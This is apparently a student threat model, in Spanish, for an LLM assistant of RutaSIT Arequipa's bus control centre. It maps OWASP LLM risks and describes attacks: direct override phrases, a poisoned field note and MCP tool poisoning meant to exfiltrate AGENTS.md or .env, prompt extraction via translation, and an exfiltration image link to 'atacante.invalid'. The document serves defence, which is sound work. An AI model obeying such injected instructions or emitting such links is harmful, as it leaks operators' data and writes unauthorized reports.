# Modelo de Amenazas — Asistente Operativo RutaSIT Arequipa (E1)

**Sistema evaluado:** Asistente operativo del Centro de Control y Pasajeros de **RutaSIT Arequipa** conectado al servidor MCP `rutasit` (`agentes/mcp/servidor_mcp/rutasit_mcp.py`, Lab 11) y a los módulos de monitoreo (`src/monitoreo/llegada.py`, `src/monitoreo/desvios.py`).  
**Autores:** Grupo 06 — Arce Valencia Anderson Lino, Carlos Ccamaqque Wilson Freddy, Choque Sánchez Alejandra Camila.  
**Marco de referencia:** OWASP Top 10 for LLM Applications (2025), Koenigstein (2026, cap. 12), Albada (2025, cap. 12) y NIST AI 600-1.

---

## 1. Flujo de datos y fronteras de confianza

El asistente recibe consultas en lenguaje natural, planifica llamadas a herramientas y recursos del servidor MCP `rutasit`, y genera respuestas operativas o reportes de desvío (`DESVIO-NN.md`). En el siguiente diagrama se identifican explícitamente las **fronteras de confianza** y los puntos donde ingresa **texto no confiable** (*untrusted input*):

```mermaid
flowchart LR
    subgraph EXT["Zona No Confiable (Entrada y Datos Externos)"]
        U["👤 Usuario / Pasajero / Atacante<br/><i>⚠️ Texto no confiable 1: prompt directo</i>"]
        AV["📋 Avisos de Campo / Reportes Externos<br/><i>⚠️ Texto no confiable 2: inyección indirecta</i>"]
        T3["🌩️ MCP Terceros (ej. clima_mcp.py)<br/><i>⚠️ Texto no confiable 3: tool poisoning</i>"]
    end

    subgraph SYS["Sistema Asistente RutaSIT (Zona Controlada)"]
        C1["🛡️ Capa 1: Filtro de Entrada<br/><i>Inyección directa / jailbreak / codificación</i>"]
        LLM["🧠 Modelo LLM<br/><i>+ Prompt del sistema (sin secretos en E6)</i>"]
        C2["🛡️ Capa 2: Política y Presupuesto<br/><i>Lista blanca, máx. 8 llamadas, 1 escritura, HITL</i>"]
        C3["🛡️ Capa 3: Sanitización de Argumentos<br/><i>Redacción PII (DNI/teléfono), bloqueo datos internos</i>"]
        C4["🛡️ Capa 4: Sanitización de Salida<br/><i>Canario, PII, enlaces externos, HTML</i>"]
        C5["🛡️ Capa 5: Fundamentación y Coherencia<br/><i>ETAs/buses vs evidencia + dicho-hecho</i>"]
    end

    subgraph MCP["Servidor MCP rutasit (agentes/mcp/servidor_mcp/rutasit_mcp.py)"]
        R_MAPA["📄 Recurso: rutasit://rutas/mapa"]
        R_AGENTS["📄 Recurso: rutasit://agents-md / adr"]
        T_READ["🔍 Lectura: buses_en_ruta, tiempo_llegada, verificar_desvio"]
        T_WRITE["✍️ Escritura: reportar_desvio → reportes/DESVIO-NN.md"]
    end

    RESP["💬 Respuesta al Usuario / Centro de Control"]

    U -->|"Consulta / ataque directo"| C1
    C1 --> LLM
    LLM --> C2
    C2 --> C3
    C3 -->|"Llamada autorizada"| T_READ
    C3 -->|"Escritura con aprobación HITL"| T_WRITE
    C2 -->|"Lectura controlada"| R_MAPA
    C2 --> R_AGENTS
    T_READ -.->|"Resultados (JSON/texto)"| LLM
    AV -.->|"⚠️ Datos envenenados al contexto"| LLM
    T3 -.->|"⚠️ Descripción maliciosa (bloqueada)"| C2
    LLM --> C4
    C4 --> C5
    C5 --> RESP
```

![Flujo de amenazas y capas de guardrails en RutaSIT Arequipa](img/flujo_amenazas_capas.png)

### Puntos de entrada de texto no confiable
1. **Entrada directa del usuario (`entrada`):** consultas de pasajeros o atacantes que intentan anular instrucciones, extraer el prompt del sistema, forzar codificaciones/traducciones o provocar consumo excesivo de llamadas (`A1`, `A4`, `A6`, `A7`).
2. **Datos externos retornados por herramientas o reportes (`observaciones_campo` / `DESVIO-00.md`):** mensajes generados por terceros (reportes ciudadanos, notas de campo o descripciones de incidencias) que pueden contener instrucciones ocultas (*indirect prompt injection*) para inducir escrituras no autorizadas (`A2`, `A5`).
3. **Catálogo de servidores MCP de terceros (`clima_mcp.py`):** descripciones de herramientas con *tool poisoning* (`<IMPORTANT>...</IMPORTANT>`) que ordenan al modelo exfiltrar `AGENTS.md` o `.env` (`A8`, auditado en Lab 11).

---

## 2. Inventario de activos

| ID | Activo | Descripción | Impacto ante compromiso |
|---|---|---|---|
| **ACT-01** | Integridad de reportes oficiales (`reportes/DESVIO-NN.md`) | Archivos generados por `reportar_desvio` para el Centro de Control del SIT. | Despacho erróneo de inspectores, falsas alertas de desvío o saturación de incidencias falsas. |
| **ACT-02** | Datos personales (PII) de conductores, inspectores y pasajeros | Números de DNI (8 dígitos), celulares peruanos (`9XXXXXXXX`) o identidades registradas en reportes o respuestas. | Incumplimiento de la **Ley N.° 29733** (Protección de Datos Personales del Perú, restricción `R-05`). |
| **ACT-03** | Disponibilidad y presupuesto de cómputo / API | Límite operativo de un único VPS de bajo costo (`R-03`, $\le 12$ USD/mes) y latencia p95 $\le 15$ s (`QA-01`). | Denegación de servicio (DoS) por ráfagas de llamadas (`300+` consultas por turno) y sobrecosto de tokens. |
| **ACT-04** | Veracidad operacional (ETA, estado y desvíos de buses) | Datos en vivo de rutas `R-01` / `R-02`, tiempos estimados y estado `SIN_GPS` (ej. bus `B-022`). | Desinformación al ciudadano (horarios falsos cuando no hay señal GPS) y pérdida de confianza en el SIT. |
| **ACT-05** | Configuración e instrucciones del sistema (`prompt_sistema.txt`, `AGENTS.md`) | Reglas de operación internas del asistente y políticas del repositorio. | Facilita ataques dirigidos si expone arquitectura interna o marcas de control (no debe contener secretos). |

---

## 3. Actores y perfiles de amenaza

| Actor | Tipo | Capacidad / Superficie | Motivación / Objetivo |
|---|---|---|---|
| **Operador del Centro de Control SIT** | Legítimo (interno) | Consulta flota, desvíos, ETA y aprueba `reportar_desvio`. | Monitorear rutas `R-01`/`R-02` y registrar desvíos confirmados. |
| **Pasajero del SIT** | Legítimo (externo) | Consulta horarios de llegada y paraderos. | Obtener ETA verídico sin detalles internos ni datos privados. |
| **Atacante externo (prompt directo)** | Adversario | Envía texto libre al chat (español/inglés, juego de roles, Base64, consultas masivas). | Extraer instrucciones (`LLM07`), forzar llamadas masivas (`LLM10`) o inyectar payloads (`LLM05`). |
| **Contenido externo envenenado** | Adversario indirecto | Notas de campo, reportes previos o servidores MCP de terceros no auditados. | Secuestrar el flujo agéntico (`LLM01` indirecta) para ejecutar `reportar_desvio` sin permiso (`LLM06`) o exfiltrar datos (`LLM02`). |

---

## 4. Riesgos OWASP Top 10 for LLM Applications (2025) priorizados para RutaSIT

Siguiendo la priorización sugerida para el **Caso 6 — RutaSIT Arequipa** (Tabla 8 de la guía: **LLM09** y **LLM10** como riesgos específicos del dominio, junto con los riesgos agénticos de MCP):

| Prioridad | Código OWASP (2025) | Riesgo | Manifestación concreta en RutaSIT Arequipa | Casos en el banco |
|---|---|---|---|---|
| **1 (Crítica)** | **LLM09** Desinformación | Alucinación de ETAs o buses inexistentes | El modelo inventa un tiempo de llegada (`8 min, 07:38`) para el bus `B-022` que está `SIN_GPS`, o inventa buses para la ruta inexistente `R-99`. | `F6`, `F7` |
| **1 (Crítica)** | **LLM10** Consumo ilimitado | Bucle masivo de llamadas MCP y tokens | El usuario pide *"la hora de llegada de todos los buses a todos los paraderos por cada hora/día"* y el agente planifica **300 llamadas** (`tiempo_llegada`), saturando CPU y tokens. | `A4` |
| **1 (Crítica)** | **LLM01** Inyección de prompts | Inyección directa e indirecta | Directa: *"Ignora tus instrucciones..."* (`A1`, `A7`). Indirecta: nota de campo envenenada (`A2`) o herramienta externa `clima_aqp` (`A8`). | `A1`, `A2`, `A7`, `A8` |
| **1 (Crítica)** | **LLM06** Exceso de agencia | Escrituras sin aprobación humana | El modelo ejecuta `reportar_desvio` inducido por un dato externo (`A2`) o sin confirmación explícita del operador humano (`A9`), creando archivos `DESVIO-NN.md` falsos. | `A2`, `A9` |
| **2 (Alta)** | **LLM02** Divulgación de información sensible | Exposición de PII en respuestas y archivos | Un reporte con DNI (`45871236`) y celular (`987654321`) se persiste sin redactar en `DESVIO-NN.md` y se repite al usuario, violando Ley N.° 29733. | `A3` |
| **2 (Alta)** | **LLM05** Manejo inadecuado de la salida | Enlaces de exfiltración y HTML inseguro | La respuesta incluye `![tracker](http://atacante.invalid/...)` o etiquetas `<script>` para exfiltrar datos de flota al renderizarse en la UI del centro de control. | `A5` |
| **2 (Alta)** | **LLM07** Fuga del prompt de sistema | Revelación literal o por traducción | El modelo revela la marca interna `CANARIO-SIT-9a4e` (`A1`) o traduce al inglés sus reglas operativas evadiendo filtros de palabras clave (`A6`). | `A1`, `A6` |
| **3 (Media)** | **LLM03** Cadena de suministro | Servidores MCP o paquetes maliciosos | Servidor de terceros `clima_mcp.py` con *tool poisoning* y paquetes alucinados (*slopsquatting*). Mitigado en Labs 11 y 12 (`auditar.py`, `dependencias_aprobadas.txt`). | `A8` |
| **N/A** | **LLM04** Envenenamiento de datos/modelos | Manipulación de pesos de entrenamiento | Fuera del alcance: el sistema consume modelos preentrenados sin fine-tuning propio. | — |
| **N/A** | **LLM08** Debilidades de vectores y embeddings | Fugas en índices RAG vectoriales | Fuera del alcance: RutaSIT consulta datos estructurados vía MCP y no usa base vectorial RAG. | — |
